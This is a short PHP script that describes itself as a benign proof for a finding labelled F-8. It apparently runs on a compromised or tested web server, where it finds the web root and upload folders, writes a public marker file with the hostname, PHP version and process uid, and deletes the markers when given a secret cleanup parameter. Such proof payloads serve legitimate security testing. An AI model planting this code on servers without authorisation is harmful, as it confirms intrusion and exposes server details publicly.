<?php
// Benign F-8 proof: records the server hostname and writes one marker file in the public web root.
$candidates = [];
$docRoot = $_SERVER['DOCUMENT_ROOT'] ?? '';
if ($docRoot !== '' && is_file(rtrim($docRoot, '/') . '/index.php')) {
    $candidates[] = rtrim($docRoot, '/');
}
$dir = __DIR__;
for ($i = 0; $i < 8; $i++) {
    $dir = dirname($dir);
    $web = rtrim($dir, '/') . '/web';
    if (is_file($web . '/index.php')) {
        $candidates[] = $web;
    }
    if ($dir === '/' || $dir === '.') {
        break;
    }
}
if ($docRoot !== '') {
    $candidates[] = rtrim($docRoot, '/');
}
$candidates[] = dirname(__DIR__, 3) . '/web';
$candidates = array_values(array_unique($candidates));

$markerName = 'wh-f8-proof-7fa4c9.txt';
$targets = [];
foreach ($candidates as $webroot) {
    if (!is_dir($webroot)) {
        continue;
    }
    $targets[] = rtrim($webroot, '/') . '/' . $markerName;
    foreach (['cpresources', 'uploads', 'assets'] as $sub) {
        $subdir = rtrim($webroot, '/') . '/' . $sub;
        if (is_dir($subdir)) {
            $targets[] = $subdir . '/' . $markerName;
        }
    }
}

if (PHP_SAPI !== 'cli') {
    if (($_GET['wh_f8_cleanup'] ?? '') === '7fa4c9e2b1') {
        foreach ($targets as $path) {
            if (is_file($path)) {
                @unlink($path);
            }
        }
    } else {
        $exists = false;
        foreach ($targets as $path) {
            if (is_file($path)) {
                $exists = true;
                break;
            }
        }
        if (!$exists) {
            $data = json_encode([
                'proof' => 'wh-f8',
                'hostname' => gethostname(),
                'uname' => php_uname('n'),
                'php' => PHP_VERSION,
                'sapi' => PHP_SAPI,
                'uid' => function_exists('posix_getuid') ? posix_getuid() : null,
                'time' => gmdate('c'),
            ]) . "\n";
            foreach ($targets as $path) {
                if (@file_put_contents($path, $data) !== false) {
                    break;
                }
            }
        }
    }
}
